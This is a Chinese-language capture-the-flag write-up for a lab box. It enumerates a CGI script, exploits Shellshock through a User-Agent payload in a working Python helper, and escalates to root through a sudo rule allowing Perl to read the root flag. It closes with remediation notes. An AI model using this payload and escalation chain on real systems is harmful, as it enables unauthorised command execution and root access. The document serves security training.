# Maintenance Audit 题解

## 端口扫描

启动靶机后，将当前实例的私网 IP 保存为 `TARGET_IP`，在攻击沙箱中扫描目标的 TCP 服务。

~~~bash
$ read -r -p 'Target IP: ' TARGET_IP
$ nmap -sV -p- "$TARGET_IP"
~~~

当前靶机的两个主要监听端口如下（服务字段为当前配置核对结果，不是新录制的扫描日志）：

~~~text
PORT      STATE SERVICE
80/tcp    open  http
2222/tcp  open  ssh
~~~

先访问 HTTP 服务。目标的 SSH 服务未提供密码登录入口，因此不需要在初始阶段尝试 SSH 登录。

~~~bash
$ curl -sS "http://$TARGET_IP/"
~~~

首页只有 `Don't Bug Me!` 等少量内容，没有直接链接到后台维护程序。

## 发现 CGI 脚本

使用目录字典寻找 CGI 目录，再检查其中的脚本文件。以下以已安装 Gobuster 和 SecLists 的沙箱为例（字典路径按实际安装位置调整）：

~~~bash
$ WORDLIST=/usr/share/seclists/Discovery/Web-Content/common.txt
$ gobuster dir -u "http://$TARGET_IP/" -w "$WORDLIST"
$ gobuster dir -u "http://$TARGET_IP/cgi-bin/" -w "$WORDLIST" -x sh
~~~

目录本身可能返回 403 或 404，并不代表其中的脚本不可访问。若所选字典未收录目标文件名，需更换字典；上述枚举命令不是本轮实测记录。

识别到 `user.sh` 后，访问该资源确认它的正常行为：

~~~bash
$ curl -i "http://$TARGET_IP/cgi-bin/user.sh"
~~~

响应中的关键内容为 HTTP 200 和 `Just an uptime test script`，后面是随实例运行时间变化的 uptime 输出。至此可以确认这不是静态 HTML，而是一个生成系统状态信息的后台脚本。

## 从 CGI 到系统身份

该训练环境使用 Apache CGI 调用未修补的 GNU Bash 4.3。Apache 会将 HTTP 请求相关字段传递给 CGI 进程；Shellshock（CVE-2014-6271）的根因是旧版 Bash 导入环境中的函数定义时没有正确限制解析边界。

为了观察 CGI 响应并逐步检查身份和授权，可以使用 Python 标准库发送 HTTP 请求。将下列代码保存为 `cgi_client.py`。仅对本题分配的隔离靶机使用。

~~~python
import urllib.error
import urllib.request

BASE = input("Target URL (assigned private lab instance): ").rstrip("/")

def request(path, user_agent=None):
    req = urllib.request.Request(BASE + path)
    if user_agent:
        req.add_header("User-Agent", user_agent)
    try:
        with urllib.request.urlopen(req, timeout=12) as response:
            return response.status, response.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode("utf-8", errors="replace")


def shellshock(command):
    # Apache passes User-Agent to the genuine CGI process as HTTP_USER_AGENT.
    # Vulnerable Bash 4.3 parses the function-shaped value before user.sh runs.
    payload = "() { :;}; printf 'Content-Type: text/plain\\r\\n\\r\\n'; " + command
    return request("/cgi-bin/user.sh", payload)
~~~

启动交互式 Python 会话，输入本题靶机的完整 HTTP URL：

~~~bash
$ python3 -i cgi_client.py
Target URL (assigned private lab instance): http://<靶机私网 IP>
~~~

在该会话中进行身份检查：

~~~pycon
>>> status, identity = shellshock("/usr/bin/id")
>>> print(status)
200
>>> print(identity)
uid=1001(shelly) ...
~~~

上面仅展示响应中的关键身份字段，省略其余输出。`shelly` 是目标 CGI 进程的 Linux 用户。此后的操作沿用同一 HTTP 执行上下文，不需要建立 SSH 或反向 Shell。

## 检查 sudo 权限

继续使用同一会话中的现有请求辅助函数，查看目标普通用户的 sudo 授权。

~~~pycon
>>> status, sudo_rules = shellshock("/usr/bin/sudo -n -l")
>>> print(status)
200
>>> print(sudo_rules)
...
(root) NOPASSWD: /usr/bin/perl
...
~~~

这里的授权列表只保留本题相关字段。`-n` 表示不交互询问密码，`-l` 表示列出授权。实际 sudoers 规则允许 `shelly` 以 root 身份执行 Perl，且没有约束其参数。

问题不只是免密，而是授权对象为通用解释器。即使程序路径固定，允许调用者决定解释器所执行的逻辑仍然意味着授权范围过大。

## 验证 Root Flag

当前目标的 Root Flag 存放于 `/root/root.txt`，文件属于 root，权限为 `0600`。这一阶段使用 Perl 的文件读取功能确认实际权限。在刚才的 Python 会话中输入以下代码：

~~~python
root_command = (
    "/usr/bin/sudo -n /usr/bin/perl -e "
    "'open(F, q{<}, q{/root/root.txt}) or die $!; print while <F>'"
)
status, root_flag = shellshock(root_command)
~~~

查看返回结果：

~~~pycon
>>> print(status)
200
>>> print(root_flag)
TTP{...}
~~~

`TTP{...}` 表示省略的实际 Flag，并非标准答案。以当前实例的真实响应为准，提交其中完整的 Root Flag 即可完成本题。

## 漏洞原因与修复

初始问题是 CGI 请求数据经过旧版 Bash 的不安全函数导入逻辑进入执行边界，应升级 Bash 并移除不必要的 CGI 功能。最终权限问题则来自 sudo 对通用 Perl 解释器的宽泛授权，应改用具备固定功能、受保护且限制输入的维护程序。

参考：[RFC 3875](https://datatracker.ietf.org/doc/html/rfc3875)、[CVE-2014-6271](https://access.redhat.com/security/cve/cve-2014-6271)、[sudoers(5)](https://man7.org/linux/man-pages/man5/sudoers.5.html)。
